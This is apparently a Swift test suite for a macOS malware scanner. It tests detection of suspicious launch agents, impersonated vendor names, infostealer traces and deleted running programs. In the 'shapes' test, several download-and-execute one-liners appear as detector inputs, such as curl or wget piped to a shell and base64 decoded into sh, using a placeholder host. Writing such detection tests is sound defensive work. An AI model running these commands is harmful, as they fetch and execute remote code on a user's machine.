import Foundation
import Testing
@testable import SweepCore

private func entry(_ arguments: [String], script: String? = nil, program: String? = nil,
                   mechanism: PersistenceEntry.Mechanism = .launchAgent,
                   keptRunning: Bool = false) -> PersistenceEntry {
    var entry = PersistenceEntry(mechanism: mechanism, configPath: "/x/a.plist",
                                 programPath: program ?? arguments.first, arguments: arguments,
                                 scriptPath: script)
    entry.runAtLoad = keptRunning
    entry.keepAlive = keptRunning
    return entry
}

private func flagged(_ entry: PersistenceEntry, status: CodeSignature.Status? = .notarized) -> [String] {
    LaunchShapes.signals(for: entry, home: "/Users/a") { status }.map(\.detail)
}

@Suite("Startup item commands")
struct LaunchShapeTests {

    @Test("A script in a home or temporary folder, run by a shell, osascript or Python")
    func scripts() {
        #expect(flagged(entry(["/bin/sh", "/Users/a/.x.sh"], script: "/Users/a/.x.sh")).count == 1)
        #expect(flagged(entry(["/usr/bin/osascript", "/tmp/a.scpt"], script: "/tmp/a.scpt")).count == 1)
        #expect(flagged(entry(["/usr/bin/env", "python3", "/Users/a/b.py"], script: "/Users/a/b.py")).count == 1)
        #expect(flagged(entry(["/usr/local/bin/node", "/Users/a/s.js"], script: "/Users/a/s.js")).isEmpty)
        #expect(flagged(entry(["/bin/sh", "/opt/homebrew/s.sh"], script: "/opt/homebrew/s.sh")).isEmpty)
    }

    @Test("Downloads piped to an interpreter and base64 are seen; ordinary commands are not")
    func shapes() {
        for command in ["curl -s http://x.test/a | sh", "wget -qO- x.test|/bin/bash",
                        "bash -c \"$(curl -fsSL x.test)\"", "echo aGk= | base64 --decode | sh",
                        "python3 -c " + String(repeating: "aGVsbG8gV29ybGQx", count: 6)] {
            #expect(flagged(entry(["/bin/sh", "-c", command])).isEmpty == false, "\(command)")
        }
        for command in ["curl -s x.test -o /tmp/a", "curl x.test | shasum", "base64 photo.png > a.txt",
                        "/Users/a/" + String(repeating: "Ab1/", count: 30)] {
            #expect(flagged(entry(["/bin/sh", "-c", command])).isEmpty, "\(command)")
        }
        // The line is judged and then left out of what is shown.
        #expect(flagged(entry(["curl x.test | sh"], mechanism: .shellInit)).count == 1)
    }

    @Test("Kept running and started at login counts only for unsigned code outside Homebrew")
    func keptRunning() {
        let agent = entry(["/Users/a/bin/d"], keptRunning: true)
        #expect(flagged(agent, status: .unsigned).count == 1)
        #expect(flagged(agent, status: .adHoc).count == 1)
        #expect(flagged(agent, status: .developerID).isEmpty)
        #expect(flagged(agent, status: nil).isEmpty)
        #expect(flagged(entry(["/opt/homebrew/opt/x/bin/x"], keptRunning: true), status: .adHoc).isEmpty)
    }

    @Test("A flagged item is listed for review only: not a threat, not ticked, not baselined")
    func reviewOnly() async throws {
        let f = Fixture("shape-review")
        let script = f.dir("bin") + "/x.sh"
        try "#!/bin/sh\n".write(toFile: script, atomically: true, encoding: .utf8)
        let plist = f.dir("Library/LaunchAgents") + "/a.b.plist"
        try PropertyListSerialization.data(
            fromPropertyList: ["Label": "a.b", "ProgramArguments": ["/bin/sh", script], "RunAtLoad": true,
                               "KeepAlive": ["SuccessfulExit": false]], format: .xml, options: 0)
            .write(to: URL(fileURLWithPath: plist))
        #expect(PersistenceEnumerator(home: f.root).parseLaunchd(path: plist, mechanism: .launchAgent)?.keepAlive == true)
        let report = try await MalwareScanner().scan(context: ProtectionContext(
            home: f.root, roots: [f.root + "/bin"], scanSystemDomains: false,
            signature: { _ in fakeSignature(.adHoc, cdhash: "c") }))
        let noted = try #require(report.review?.first)
        #expect(noted.path == plist)
        #expect(noted.confidence == .low && !noted.autoSelected)
        #expect(report.threats.isEmpty)
        #expect(!report.isTrulyClean)
        #expect(report.cleanCDHashes?.isEmpty == true)
    }
}

@Suite("Borrowed names")
struct ImpersonationTests {

    private func claims(_ identifiers: [String], name: String? = nil, _ status: CodeSignature.Status,
                        team: String? = nil) -> String? {
        Impersonation.signals(identifiers: identifiers, appName: name,
                              signature: fakeSignature(status, teamID: team)).first?.name
    }

    @Test("Another team using Apple's, Google's or a wallet's name")
    func others() {
        #expect(claims(["com.apple.helper"], .notarized, team: "ZZZ") == "Apple")
        #expect(claims(["com.google.Chrome"], .developerID, team: "ZZZ") == "Google")
        #expect(claims([], name: "Google Chrome", .adHoc) == "Google")
        #expect(claims([], name: "Ledger Live", .unsigned) == "Ledger Live")
    }

    @Test("The makers' own code and web-app shims are left alone")
    func genuine() {
        #expect(claims(["com.google.Chrome"], name: "Google Chrome", .notarized, team: "EQHXZ8M8AV") == nil)
        #expect(claims(["com.apple.dt.Xcode"], .appStore) == nil)
        #expect(claims(["com.apple.Safari"], name: "Safari", .appleSystem) == nil)
        #expect(claims(["com.apple.x"], .undetermined) == nil)
        for shim in ["com.google.Chrome.app.abc", "com.apple.Safari.WebApp.1", "com.apple.ScriptEditor.id.x"] {
            #expect(claims([shim], .adHoc) == nil)
        }
        // No Team ID is on record for a wallet, so a signed one is not judged.
        #expect(claims([], name: "Ledger Live", .notarized, team: "ZZZ") == nil)
        #expect(claims(["org.googletest.x"], name: "Googly", .unsigned) == nil)
    }

    @Test("A startup item named as Apple's that runs something else")
    func launchItems() {
        func flagged(_ label: String, _ program: String, script: String? = nil,
                     _ status: CodeSignature.Status) -> Bool {
            let entry = PersistenceEntry(mechanism: .launchAgent, configPath: "/x/\(label).plist",
                                         programPath: program, label: label, scriptPath: script)
            return !Impersonation.signals(for: entry) { status }.isEmpty
        }
        #expect(flagged("com.apple.updater", "/bin/ls", .adHoc))
        #expect(flagged("com.apple.updater", "/bin/sh", .appleSystem))
        #expect(!flagged("com.apple.updater", "/bin/ls", .appleSystem))
        #expect(!flagged("com.example.updater", "/bin/ls", .adHoc))
    }

    @Test("Accused even when trusted, and only for review")
    func beforeTrust() async throws {
        let f = Fixture("impersonation")
        f.file("tools/x.bin", bytes: 8)
        try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: f.root + "/tools/x.bin")
        let report = try await MalwareScanner().scan(context: ProtectionContext(
            home: f.root, roots: [f.root + "/tools"], scanSystemDomains: false,
            signature: { _ in fakeSignature(.notarized, teamID: "ZZZ", signingID: "com.google.Keystone") }))
        #expect(report.findings.isEmpty)
        #expect(report.review?.first?.signals.first?.kind == .impersonation)
    }
}

@Suite("Infostealer traces")
struct InfostealerTraceTests {

    @Test("Named files are noted without being read; folders of the same name are not")
    func named() async throws {
        let f = Fixture("traces")
        f.file(".pass", bytes: 8)
        f.file(".mainhelper", bytes: 8)
        f.dir(".agent")
        #expect(InfostealerTraces.files(home: f.root) == [f.root + "/.pass", f.root + "/.mainhelper"])
        let report = try await MalwareScanner().scan(context: ProtectionContext(
            home: f.root, roots: [], scanSystemDomains: false))
        #expect(report.findings.isEmpty)
        #expect(report.review?.count == 2)
        #expect(report.review?.allSatisfy { $0.sha256 == nil && $0.confidence == .low } == true)
    }

    @Test("A fake GoogleUpdate behind a Keystone agent")
    func keystone() {
        func flagged(_ label: String, _ program: String, team: String?) -> Bool {
            let entry = PersistenceEntry(mechanism: .launchAgent, configPath: "/x/\(label).plist",
                                         programPath: program, label: label)
            return !InfostealerTraces.signals(for: entry) { team }.isEmpty
        }
        #expect(flagged("com.google.keystone.agent", "/Users/a/GoogleUpdate", team: nil))
        #expect(!flagged("com.google.keystone.agent", "/Users/a/GoogleUpdate", team: "EQHXZ8M8AV"))
        #expect(!flagged("com.google.keystone.agent", "/Users/a/GoogleSoftwareUpdateAgent", team: nil))
        #expect(!flagged("com.example.agent", "/Users/a/GoogleUpdate", team: nil))
    }

    @Test("Hidden programs one level down, and nothing deeper or visible")
    func hidden() throws {
        let f = Fixture("traces-hidden")
        for name in [".a", ".d/.b", ".d/c", ".d/e/.f", "g/.h", "i", ".plain"] {
            f.file(name, bytes: 4)
            guard name != ".plain" else { continue }
            try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: f.root + "/" + name)
        }
        #expect(InfostealerTraces.hiddenPrograms(home: f.root) == [f.root + "/.a", f.root + "/.d/.b"])
    }

    @Test("A missing download mark tips two signals into a low finding, never a medium one")
    func unmarked() {
        func verdict(_ kinds: [Signal.Kind]) -> ThreatCorrelator.Verdict {
            ThreatCorrelator().classify(ThreatCorrelator.Input(
                signature: fakeSignature(.unsigned), signals: kinds.map { Signal(kind: $0, detail: "", source: "") },
                trust: .untrusted))
        }
        #expect(verdict([.unsigned, .noQuarantineFlag]).threat == .clean)
        #expect(verdict([.unsigned, .hiddenExecutable]).threat == .clean)
        #expect(verdict([.unsigned, .hiddenExecutable, .noQuarantineFlag]).confidence == .low)
        #expect(verdict([.unsigned, .hiddenExecutable, .persists, .noQuarantineFlag]).confidence == .low)
    }

    @Test("A hidden script a startup item runs without an executable bit is seen")
    func hiddenScript() async throws {
        let f = Fixture("traces-script")
        // Somewhere unusual, so that being hidden is the third signal that makes a finding.
        let script = f.dir("Public") + "/.x.py"
        try "print()\n".write(toFile: script, atomically: true, encoding: .utf8)
        try PropertyListSerialization.data(
            fromPropertyList: ["Label": "a.b", "ProgramArguments": ["/usr/bin/python3", script]],
            format: .xml, options: 0)
            .write(to: URL(fileURLWithPath: f.dir("Library/LaunchAgents") + "/a.b.plist"))
        let report = try await MalwareScanner().scan(context: ProtectionContext(
            home: f.root, roots: [], scanSystemDomains: false))
        let found = try #require(report.findings.first { $0.path == script })
        #expect(found.confidence == .low && !found.autoSelected)
        #expect(found.signals.contains { $0.kind == .hiddenExecutable })
    }
}

@Suite("Deleted running programs")
struct DeletedProgramTests {

    @Test("A real process whose file is removed is still found, by its old path")
    func real() throws {
        let f = Fixture("deleted-real")
        let source = f.dir("src") + "/main.c"
        try "#include <unistd.h>\nint main(void) { sleep(30); return 0; }".write(
            toFile: source, atomically: true, encoding: .utf8)
        let binary = f.dir("bin") + "/gone"
        #expect(try run("/usr/bin/xcrun", ["clang", "-o", binary, source]) == 0)
        let process = Process()
        process.executableURL = URL(fileURLWithPath: binary)
        try process.run()
        defer { process.terminate() }
        #expect(ProcessInventory.deletedPath(of: process.processIdentifier) == nil)
        try FileManager.default.removeItem(atPath: binary)
        #expect(ProcessInventory.deletedPath(of: process.processIdentifier) == FS.normalize(binary))
        #expect(ProcessInventory.running().contains { $0.pid == process.processIdentifier && $0.gone })
    }

    @Test("Updates and rebuilds are not reported")
    func replaced() {
        let there: Set<String> = ["/Applications/A.app", "/opt/homebrew/Cellar/x", "/Users/a"]
        func replaced(_ path: String) -> Bool { ProcessInventory.wasReplaced(path) { there.contains($0) } }
        #expect(replaced("/Applications/A.app/Contents/MacOS/old"))
        #expect(replaced("/opt/homebrew/Cellar/x/1.2.0/bin/x"))
        #expect(replaced("/Users/a/.local/share/claude/versions/2.1.0"))
        #expect(replaced("/Users/a/p/.build/debug/t"))
        #expect(!replaced("/Users/a/.helper"))
        #expect(!replaced("/tmp/x/agent"))
    }

    @Test("Noted for review only")
    func noted() async throws {
        let f = Fixture("deleted-noted")
        var process = ProcessInventory.Process(pid: 1, path: f.root + "/.helper")
        process.gone = true
        let gone = [process]
        let report = try await MalwareScanner().scan(context: ProtectionContext(
            home: f.root, roots: [], scanSystemDomains: false, processes: { gone }))
        #expect(report.findings.isEmpty)
        #expect(report.review?.map(\.path) == [f.root + "/.helper"])
    }
}
